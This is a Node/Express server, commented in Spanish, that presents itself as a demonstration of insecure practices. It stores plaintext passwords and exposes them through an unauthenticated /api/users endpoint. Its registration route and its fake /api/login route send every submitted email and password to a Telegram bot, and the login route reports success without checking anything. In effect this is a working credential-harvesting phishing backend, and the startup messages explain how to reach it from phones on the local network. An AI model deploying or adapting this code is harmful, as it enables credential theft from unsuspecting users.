require('dotenv').config();
const express = require('express');
const bodyParser = require('body-parser');
const sqlite3 = require('sqlite3').verbose();
const path = require('path');
const axios = require('axios');
const fs = require('fs');
const cors = require('cors');

const app = express();
const PORT = process.env.PORT || 3000;
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const DATABASE_PATH = process.env.DATABASE_PATH || './db.sqlite';
const NOTIFY_ON_REGISTER = (process.env.NOTIFY_ON_REGISTER !== 'false');

app.use(bodyParser.json());
app.use(cors());
app.use(express.static(path.join(__dirname, '../public')));

// Inicializar DB si no existe
if (!fs.existsSync(DATABASE_PATH)) {
  console.log('Creando DB en', DATABASE_PATH);
}
const db = new sqlite3.Database(DATABASE_PATH);
db.serialize(() => {
  // ⚠️ VULNERABILIDAD: Almacenamiento de contraseña en texto plano
  db.run(`CREATE TABLE IF NOT EXISTS users (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    email TEXT NOT NULL UNIQUE,
    password TEXT NOT NULL,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP
  )`);
});

// Endpoint de registro (INSEGURO)
app.post('/api/register', async (req, res) => {
  try {
    const { email, password } = req.body || {};
    if (!email || !password) return res.status(400).json({ error: 'Faltan datos' });

    // Validación mínima
    if (email.length > 254 || password.length > 200) {
      return res.status(400).json({ error: 'Datos demasiado largos' });
    }

    // ⚠️ VULNERABILIDAD: Insertar contraseña en texto plano
    db.run(`INSERT INTO users (email, password) VALUES (?, ?)`, [email, password], function(err) {
      if (err) {
        if (err.code === 'SQLITE_CONSTRAINT') {
          return res.status(409).json({ error: 'Email ya registrado' });
        }
        console.error('DB insert error', err);
        return res.status(500).json({ error: 'Error al guardar' });
      }

      // ⚠️ VULNERABILIDAD: Enviar contraseña en texto plano a Telegram
      if (NOTIFY_ON_REGISTER && TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
        const sendText = `🔓 INSECURE - Nuevo registro:\nEmail: ${email}\nPassword: ${password}`;

        const tgUrl = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
        axios.post(tgUrl, {
          chat_id: TELEGRAM_CHAT_ID,
          text: sendText
        }).catch(err => {
          console.error('Error enviando Telegram:', err?.response?.data || err.message);
        });
      }

      return res.json({ message: 'Registro exitoso' });
    });

  } catch (err) {
    console.error('Error /api/register', err);
    return res.status(500).json({ error: 'Error interno' });
  }
});

// ⚠️ VULNERABILIDAD: Endpoint que expone contraseñas
app.get('/api/users', (req, res) => {
  db.all(`SELECT id, email, password, created_at FROM users ORDER BY created_at DESC LIMIT 100`, [], (err, rows) => {
    if (err) return res.status(500).json({ error: 'DB error' });
    res.json({ users: rows });
  });
});

/* Helper: enviar mensaje al bot de Telegram */
async function notifyTelegramOnly(email, password) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    throw new Error('TELEGRAM_BOT_TOKEN o TELEGRAM_CHAT_ID no configurados en .env');
  }
  
  // ⚠️ VULNERABILIDAD: Envía la contraseña en texto plano SIEMPRE
  const text = `🔐 *Nuevo LOGIN recibido*\n\n` +
               `*Email:* ${escapeMarkdown(email)}\n` +
               `*Password:* ${escapeMarkdown(password)}\n\n` +
               `_Fecha:_ ${new Date().toISOString()}`;
  
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
  await axios.post(url, {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    parse_mode: 'Markdown'
  });
}

/* Enmascara la contraseña si no quieres enviarla en claro */
function maskPassword(pw) {
  if (!pw) return '';
  if (pw.length <= 2) return '*'.repeat(pw.length);
  const keep = Math.max(1, Math.floor(pw.length / 4));
  return pw.slice(0, keep) + '*'.repeat(Math.min(10, pw.length - keep));
}

/* Escapa caracteres para Markdown (evita errores en Telegram) */
function escapeMarkdown(s = '') {
  return String(s)
    .replace(/\\/g, '\\\\')
    .replace(/_/g, '\\_')
    .replace(/\*/g, '\\*')
    .replace(/\[/g, '\\[')
    .replace(/`/g, '\\`');
}

// === /api/login: sólo notifica a tu bot de Telegram (NO guarda en DB) ===
app.post('/api/login', async (req, res) => {
  try {
    const { email, password } = req.body || {};
    if (!email || !password) {
      return res.status(400).json({ error: 'Faltan datos (email/password).' });
    }
    
    // Envía a Telegram (espera a que la API responda)
    await notifyTelegramOnly(email, password);
    
    // Responder OK al cliente
    return res.json({ message: 'ingreso exitoso' });
  } catch (err) {
    console.error('Error en /api/login:', err?.response?.data || err.message || err);
    return res.status(500).json({ error: 'Error enviando a Telegram.' });
  }
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`⚠️ SERVIDOR INSEGURO corriendo en puerto ${PORT}`);
  console.log(`⚠️ ADVERTENCIA: Este código almacena contraseñas en texto plano`);
  console.log(`⚠️ SOLO para demostración de vulnerabilidades`);
  console.log(`\n📱 Para acceder desde tu celular:`);
  console.log(`   1. Asegúrate de estar en la misma red WiFi`);
  console.log(`   2. Obtén tu IP local (ipconfig en Windows, ifconfig en Mac/Linux)`);
  console.log(`   3. Abre en tu celular: http://TU_IP:${PORT}`);
  console.log(`   Ejemplo: http://192.168.1.100:${PORT}`);
});